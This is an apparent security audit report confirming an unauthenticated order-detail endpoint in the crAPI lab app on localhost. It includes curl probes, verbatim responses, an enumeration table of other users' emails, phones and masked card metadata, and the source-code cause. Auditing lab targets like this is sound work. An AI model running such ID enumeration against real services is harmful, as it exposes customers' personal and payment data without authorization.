# H8 Independent Audit — Excessive Data Exposure on Order Detail

**Hypothesis:** GET `/workshop/api/shop/orders/{order_id}` returns full order plus payment gateway payload (card metadata, user PII) for any `order_id` without authentication or ownership checks.

**Auditor method:** Independent raw HTTP probes (no verifier evidence consulted). Success criterion: unauthenticated request returns another user's email/phone and payment card metadata for enumerable order IDs.

**Target:** `http://localhost:8888`  
**Date:** 2026-08-02

---

## Reproduction

### 1. Unauthenticated GET, no Authorization header

```bash
curl -sS -D - "http://localhost:8888/workshop/api/shop/orders/1"
```

**Result:** HTTP 200. Response body (verbatim):

```json
{
  "order": {
    "id": 1,
    "user": {
      "email": "adam007@example.com",
      "number": "9876895423"
    },
    "product": {
      "id": 1,
      "name": "Seat",
      "price": "10.00",
      "image_url": "images/seat.svg"
    },
    "quantity": 2,
    "status": "delivered",
    "transaction_id": "766d4728-0c49-44f9-b72c-1d91b736d4de",
    "created_on": "2026-08-02T21:49:34.534125"
  },
  "payment": {
    "transaction_id": "766d4728-0c49-44f9-b72c-1d91b736d4de",
    "order_id": 1,
    "amount": 20,
    "paid_on": "2026-08-02T21:49:34.534125",
    "card_number": "XXXXXXXXXXXX9541",
    "card_owner_name": "Adam",
    "card_type": "Visa",
    "card_expiry": "12/2027",
    "currency": "USD"
  }
}
```

### 2. ID enumeration across multiple users (still unauthenticated)

| order_id | HTTP | user.email | user.number | card_number | card_owner_name | card_type | card_expiry |
|----------|------|------------|-------------|-------------|-----------------|-----------|-------------|
| 1 | 200 | adam007@example.com | 9876895423 | XXXXXXXXXXXX9541 | Adam | Visa | 12/2027 |
| 2 | 200 | pogba006@example.com | 9876570006 | XXXXXXXXXXXX9918 | Pogba | MasterCard | 02/2029 |
| 3 | 200 | robot001@example.com | 9876570001 | XXXXXXXXXXXX8954 | Robot | MasterCard | 08/2028 |
| 5 | 200 | admin@example.com | 9010203040 | XXXXXXXXXXXX3656 | Admin | MasterCard | 10/2029 |
| 10, 99 | 500 | (nonexistent — server error, not 404/401) | | | | | |

Invalid/missing JWT does not block GET: `Authorization: Bearer invalid` still returns order 2 with full payment payload (HTTP 200).

### 3. Contrast: POST on same path *does* require JWT

```bash
curl -sS -X POST "http://localhost:8888/workshop/api/shop/orders/1"
```

**Result:** HTTP 401 `{"message":"JWT Token required!"}` — auth is enforced on write, not on GET detail.

---

## Sensitive fields exposed (excessive data exposure)

Without any credentials, any client that can guess/increment `order_id` obtains:

**User PII (order.user):**
- `email`
- `number` (phone)

**Payment / card metadata (payment):**
- `card_number` (masked PAN, last-4 visible)
- `card_owner_name`
- `card_type`
- `card_expiry`
- `transaction_id`, `amount`, `paid_on`, `currency`

No ownership check: responses for orders belonging to adam007, pogba006, robot001, and admin are all returned to an anonymous requester.

---

## Source corroboration (independent read of workshop shop views)

`OrderControlView.get` in `targets/crapi/services/workshop/crapi/shop/views.py`:

- Loads order by path id only: `Order.objects.get(id=order_id)` — no filter by requesting user.
- **No** `@jwt_auth_required` on `get` (that decorator is present on `post`).
- Builds a payment-gateway request using the order owner's full user dict and returns the gateway JSON alongside the order:  
  `response_data = dict(order=order_serializer.data, payment=payment)`.

This matches the live responses above.

---

## Verdict

**audited-confirmed**

The claim holds under independent testing: GET `/workshop/api/shop/orders/{order_id}` is unauthenticated, lacks ownership checks, and returns full order objects plus payment-gateway card metadata and user PII for enumerable order IDs.
